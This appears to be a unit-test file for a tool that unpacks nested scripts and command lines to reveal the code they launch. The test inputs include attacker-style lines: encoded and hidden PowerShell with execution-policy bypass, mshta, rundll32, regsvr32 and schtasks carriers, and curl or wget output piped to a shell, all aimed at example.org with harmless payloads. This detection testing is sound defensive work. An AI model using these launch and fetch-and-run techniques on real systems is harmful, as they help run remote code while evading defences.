"""A script starts a command, and the code inside that command gets read too. Every input is written here and does nothing harmful."""

import base64
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

import unpack_javascript
import unpack_source

ROOT = Path(__file__).resolve().parent.parent
FETCH = "iwr http://example.org/a.txt -OutFile a.txt"


def take(line):
    found = unpack_source._Handover()
    found.take(line)
    return found


def code(line):
    return [(form, data.decode().strip()) for data, form, _, _ in take(line).code]


def read(text, name, **options):
    data = text.encode()
    return unpack_source.read(data, unpack_source.language_of(data, name), name, 15, **options)


def layers(found):
    return [(item["format"], item["data"].decode().strip()) for item in found.layers]


def did(found, kind):
    return [item["detail"] for item in found.actions if item["action"] == kind]


def encoded(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


class CommandLines(unittest.TestCase):
    def test_powershell(self):
        coded = encoded(FETCH)
        for line in (f"powershell -EncodedCommand {coded}", f"powershell -e {coded}", f"powershell -nop -w hidden -ec {coded}",
                     f"pwsh /enc {coded}", f'"C:\\Program Files\\PowerShell\\7\\pwsh.exe" -en {coded}',
                     f'powershell -Command "{FETCH}"', f"powershell.exe -NoP -ExecutionPolicy Bypass -c {FETCH}",
                     f"%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe {FETCH}",
                     f'C:\\Program Files\\PowerShell\\7\\pwsh.exe -c "{FETCH}"'):
            with self.subTest(line=line):
                self.assertEqual(code(line), [("powershell", FETCH)])
        self.assertEqual(code('powershell -c "Write-Host \\"a b\\""'), [("powershell", 'Write-Host "a b"')])
        self.assertEqual(code("powershell -Enc ‹value›"), [])
        self.assertEqual(code("powershell -c ‹value›"), [])

    def test_carriers(self):
        inner, bare = f'powershell -c "{FETCH}"', f"powershell -c {FETCH}"
        for line in (f"cmd /c {inner}", f'cmd.exe /d /s /c "{inner}"', f'%COMSPEC% /k start "" /b {inner}',
                     f"conhost --headless {inner}", f"wmic process call create '{inner}'", f'forfiles /p C:\\ /c "cmd /c {bare}"',
                     f'schtasks /create /tn a /tr "{bare}"', f"C:\\Windows\\System32\\cmd.exe /c chcp 65001 >nul && {inner}"):
            with self.subTest(line=line):
                self.assertEqual(code(line), [("powershell", FETCH)])

    def test_signs_of_batch_inside_the_code_of_one_program(self):
        script = "$a = 'x^y !b! set c=1 ^'; Write-Host $a | Out-Null"
        program = "%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        self.assertEqual(code(f'cmd /c {program} "{script}"'), [("powershell", script)])

    def test_cmd_reads_one_line(self):
        self.assertEqual(code('cmd /c powershell -c "echo 1"\n;;'), [("powershell", "echo 1")])

    def test_cmd_chains(self):
        self.assertEqual(code('cmd /c "echo one>a.txt & type a.txt & del a.txt"'), [("batch", "echo one>a.txt & type a.txt & del a.txt")])
        self.assertEqual(code("cmd /c p^ow^ersh^ell -c echo 1"), [("batch", "p^ow^ersh^ell -c echo 1")])
        self.assertEqual(code('cmd /c set "A=ec" ^& call %A%ho 1')[0][0], "batch")

    def test_other_languages(self):
        for line, expected in (
                ('mshta vbscript:Execute("MsgBox 1")(window.close)', ("vbscript", 'Execute("MsgBox 1")(window.close)')),
                ('mshta "javascript:alert(1)"', ("javascript", "alert(1)")),
                ('rundll32 javascript:"\\..\\mshtml,RunHTMLApplication ";alert%201', ("javascript", "alert 1")),
                ('python -c "print(1)"', ("python", "print(1)")),
                ("/usr/bin/python3.12 -u -c 'print(1)'", ("python", "print(1)")),
                ('node -e "console.log(1)"', ("javascript", "console.log(1)")),
                ("perl -e 'print 1'", (None, "print 1")),
                ("php -r 'echo 1;'", (None, "echo 1;")),
                ("osascript -e 'say 1' -e 'say 2'", (None, "say 1\nsay 2")),
                ("sh -c 'echo 1; echo 2'", ("shell", "echo 1; echo 2")),
                ("/bin/bash -lc 'echo 1'", ("shell", "echo 1")),
                ("sudo nohup bash -c 'echo 1'", ("shell", "echo 1")),
                (f"echo {base64.b64encode(b'echo hi').decode()} | base64 -d | sh", ("shell", "echo hi")),
                ("echo 'print(1)' | python3", ("python", "print(1)")),
                ("cd /tmp; chmod +x a; ./a", ("shell", "cd /tmp; chmod +x a; ./a"))):
            with self.subTest(line=line):
                self.assertEqual(code(line), [expected])

    def test_only_a_program_and_its_arguments(self):
        for line in ('"C:\\Program Files\\App\\app.exe" /quiet', "expand.exe a.cab F:* b", "find / -name '*.txt' 2>/dev/null",
                     "ps aux | grep a", "ip -4 route show default", "cmd /c expand.exe a.cab F:* b", "net session >nul 2>&1",
                     "cmd /c chcp", "curl -fsSL http://example.org/a.txt -o /tmp/a.txt"):
            with self.subTest(line=line):
                self.assertEqual(code(line), [])

    def test_code_from_the_web(self):
        for line in ("curl -fsSL http://example.org/p.sh | bash", "wget -qO- http://example.org/p.sh | sudo sh",
                     'bash -c "$(curl -fsSL http://example.org/p.sh)"', "bash <(curl -s http://example.org/p.sh)",
                     "mshta http://example.org/p.sh", "regsvr32 /s /n /u /i:http://example.org/p.sh scrobj.dll"):
            with self.subTest(line=line):
                self.assertEqual([url for url, _ in take(line).fetched], ["http://example.org/p.sh"])

    def test_files_with_arguments(self):
        for line, expected in (("powershell -ep bypass -File C:\\a\\x.ps1 -u b", ("C:\\a\\x.ps1", ["-u", "b"], "powershell")),
                               ('wscript //B //e:vbscript "C:\\a\\x.txt" b', ("C:\\a\\x.txt", ["b"], "vbscript")),
                               ("cscript x.js", ("x.js", [], "javascript")), ("bash /tmp/x b c", ("/tmp/x", ["b", "c"], "shell")),
                               ("python x.py --a", ("x.py", ["--a"], "python"))):
            with self.subTest(line=line):
                self.assertEqual([(target, words, form) for target, words, form, _, _ in take(line).files], [expected])

    def test_limits(self):
        line = "echo 1"
        for _ in range(40):
            line = f"conhost {line}"
        self.assertEqual(code(line), [])
        for line in ("cmd /c " * 3000, "(" * 100_000, '"' * 100_000, "a|" * 50_000, "sh -c " + "'" * 9999):
            take(line)


def needs_engine(case, name):
    if name.endswith(".js") and not unpack_javascript.tool():
        case.skipTest("tools/jsrun/build.py was not run")


class Scripts(unittest.TestCase):
    def test_every_engine_hands_over(self):
        command = f"powershell -EncodedCommand {encoded(FETCH + ' ' * 3000)}"
        for text, name in ((f"import os\nos.system('{command}')\n", "a.py"),
                           (f"require('child_process').execSync('{command}')", "a.js"),
                           (f'CreateObject("WScript.Shell").Run "{command}"', "a.vbs")):
            with self.subTest(name=name):
                needs_engine(self, name)
                found = read(text, name)
                self.assertEqual(layers(found), [("powershell", FETCH)])
                self.assertIn("It goes on in code that it starts: command.ps1.", found.report("python")["about"]["text"])

    def test_once(self):
        twice = "os.system('python -c \"print(1)\"')\n    os.system('python3 -c print(1)')"
        found = read(f"import os\nfor i in range(3):\n    {twice}\n", "a.py")
        self.assertEqual(layers(found), [("python", "print(1)")])
        # What the script holds itself is not a new piece of code.
        own = "import os\nos.system('python x.py')\n"
        self.assertEqual(layers(read(own, "x.py")), [])

    def test_code_from_the_web_is_named_once(self):
        found = read("import os\nos.system('curl -fsSL http://example.org/p.sh | bash')\n", "a.py")
        self.assertEqual(did(found, "unknown-code"), ["http://example.org/p.sh (answer from the web)"])
        self.assertEqual(found.layers, [])

    def test_arguments_of_a_started_file(self):
        start = "os.system('powershell -File x.log http://example.org/w')"
        found = read(f"open('x.log','w').write('param($u) iwr $u')\nimport os\n{start}\n", "a.py")
        began = found.started["x.log"]
        self.assertEqual((began["format"], began["arguments"]), ("powershell", ["http://example.org/w"]))


class HandedOn(unittest.TestCase):
    """What a script leaves for the next one, from each language to another."""

    def after(self, text, name, form):
        """What the next piece of code of this format does with what the script left."""
        data = text.encode()
        found = unpack_source.read(data, unpack_source.language_of(data, name), name, 15)
        item = next(item for item in found.layers if item["format"] == form)
        context = found.hands_on(data, name, {})
        return unpack_source.read(item["data"], form, item["name"], 15, context=context)

    def test_variables(self):
        for text, name in (
                ("import os\nos.environ['ZZ'] = 'http://example.org/v'\nos.system('powershell -c \"iwr $env:ZZ\"')\n", "a.py"),
                ("process.env.ZZ = 'http://example.org/v'; require('child_process').execSync('powershell -c \"iwr $env:ZZ\"')", "a.js"),
                ('Set s=CreateObject("WScript.Shell")\nSet e=s.Environment("Process")\ne("ZZ")="http://example.org/v"\n'
                 's.Run "powershell -c iwr $env:ZZ"\n', "a.vbs"),
                ('@echo off\r\nset "ZZ=http://example.org/v"\r\npowershell -c "iwr $env:ZZ"\r\n', "a.cmd"),
                ('$env:ZZ="http://example.org/v"; powershell -c \'iwr $env:ZZ\'\n', "a.ps1")):
            with self.subTest(name=name):
                needs_engine(self, name)
                self.assertIn("http://example.org/v", did(self.after(text, name, "powershell"), "request"))
        script = "export ZZ=http://example.org/v; python3 -c \"import os,requests; requests.get(os.environ['ZZ'])\"\n"
        found = self.after(script, "a.sh", "python")
        self.assertEqual(did(found, "request"), ["http://example.org/v"])

    def test_the_outer_script_can_be_read(self):
        script = ('@echo off\r\npowershell -c "$l = Get-Content \'%~f0\'; iwr $l[-1].Substring(2)"\r\nexit /b\r\n'
                  '::http://example.org/last\r\n')
        self.assertIn("http://example.org/last", did(self.after(script, "a.cmd", "powershell"), "request"))

    def test_written_files(self):
        start = "powershell -c \"iwr (Get-Content C:\\\\a\\\\u.txt)\""
        for text, name in ((f"import os\nopen('C:\\\\a\\\\u.txt','w').write('http://example.org/f')\nos.system('{start}')\n", "a.py"),
                           ("var f = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\a\\\\u.txt'); "
                            f"f.Write('http://example.org/f'); f.Close(); new ActiveXObject('WScript.Shell').Run('{start}')", "a.js")):
            with self.subTest(name=name):
                needs_engine(self, name)
                self.assertIn("http://example.org/f", did(self.after(text, name, "powershell"), "request"))


class Whole(unittest.TestCase):
    """The way through unpack.py."""

    def test_layers_are_read_and_started_files_say_so(self):
        script = ("import os, subprocess\n"
                  "open('x.log', 'w').write('param($u) iwr $u')\n"
                  "os.system('powershell -ep bypass -File x.log http://example.org/w')\n"
                  "os.system('python -c \"import os; os.remove(chr(97))\"')\n")
        environment = {**os.environ, "PEELBACK_UNSAFE_HOST_CLI": "1"}
        with tempfile.TemporaryDirectory() as temporary:
            path, folder = Path(temporary) / "start.py", Path(temporary) / "out"
            path.write_text(script)
            subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), str(path), "-o", str(folder), "--unpack-only", "--recursive"],
                           check=True, capture_output=True, env=environment)
            report = json.loads((folder / "report.json").read_text())
            summary = (folder / "summary.md").read_text()
            byformat = {item["format"]: item for item in report["layers"] if item["parent"] == 0}
            self.assertEqual(byformat["powershell"]["run"], "started")
            self.assertEqual(byformat["powershell"]["launches"][0]["command"], "powershell -ep bypass -File x.log http://example.org/w")
            inner = [json.loads((folder / item["pe_report"]).read_text()) for item in byformat.values()]
            done = [(row["kind"], row["detail"]) for item in inner for row in item["behavior"]]
            self.assertIn(("request", "http://example.org/w"), done)
            # A next step in the same language is read too.
            self.assertIn(("delete", "a"), done)
            self.assertIn("It goes on in code that it starts:", summary)


if __name__ == "__main__":
    unittest.main()
